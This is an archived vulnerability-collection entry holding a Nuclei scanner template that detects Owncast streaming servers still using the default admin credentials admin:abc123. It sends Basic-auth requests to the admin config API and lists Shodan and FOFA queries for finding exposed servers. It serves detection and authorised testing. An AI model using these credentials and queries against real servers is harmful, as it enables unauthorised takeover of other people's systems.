---
title: 'owncast-default-login: Owncast - Default Credentials'
cve: ''
severity: 高危
type: ''
vendor: owncast_project
product: Owncast
published: '2026-04-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/owncast-default-login.yaml
biupoc_url: https://poc.biu.life/ti/S6-zl05M1JJklrmHIEjU3vz728VerfHjmKzWvMwyN44PX7La9xEJCI6cV55uGihmSs2ENneSIBVO1NS8Z0k0Wv1Nvw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/owncast-default-login.yaml
- https://s4e.io/tools/owncast-default-credentials-scanner
- https://owncast.online/docs/configuration/
- https://owncast.online/quickstart/configure/
- https://cve.imfht.com/poc_detail/fc700e22a0a82cd245bf9a185f8087c45ea4b658
---

# owncast-default-login: Owncast - Default Credentials

> 数据来源：[BiuPoC](https://poc.biu.life/ti/S6-zl05M1JJklrmHIEjU3vz728VerfHjmKzWvMwyN44PX7La9xEJCI6cV55uGihmSs2ENneSIBVO1NS8Z0k0Wv1Nvw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Owncast
- **收录日期**：2026-04-09
- **PoC 状态**：Public

## 描述

Detected Owncast using default admin credentials admin:abc123. The admin API was accessible via HTTP Basic authentication, allowing full server configuration access.

## PoC

```yaml
id: owncast-default-login

info:
  name: Owncast - Default Credentials
  author: 0x_Akoko
  severity: high
  description: |
    Detected Owncast using default admin credentials admin:abc123. The admin API was accessible via HTTP Basic authentication, allowing full server configuration access.
  reference:
    - https://owncast.online/docs/configuration/
    - https://owncast.online/quickstart/configure/
  metadata:
    max-request: 2
    verified: true
    shodan-query: http.title:"Owncast"
    fofa-query: app="Owncast"
  tags: default-login,owncast,streaming,admin,vuln

variables:
  username: admin
  password: abc123

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /api/status HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        internal: true
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "versionNumber", "online")'
          - 'contains(content_type, "application/json")'
        condition: and

  - raw:
      - |
        GET /api/admin/serverconfig HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ":" + password)}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "instanceDetails", "ffmpegPath")'
          - 'contains(content_type, "application/json")'
        condition: and
# digest: 490a0046304402206df23179e55e671cf907cf48f873ec2562ee83a233f9bc772b39632b3da5c93d022064a9bca13ad3577539ec6dfb500e3dac150899795ca1c1e9504c17e92d8e4896:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_owncast-default-login-owncast-default-credentials.yaml`](../../pocs/2026/2026_owncast-default-login-owncast-default-credentials.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/owncast-default-login.yaml
- https://s4e.io/tools/owncast-default-credentials-scanner
- https://owncast.online/docs/configuration/
- https://owncast.online/quickstart/configure/
- https://cve.imfht.com/poc_detail/fc700e22a0a82cd245bf9a185f8087c45ea4b658
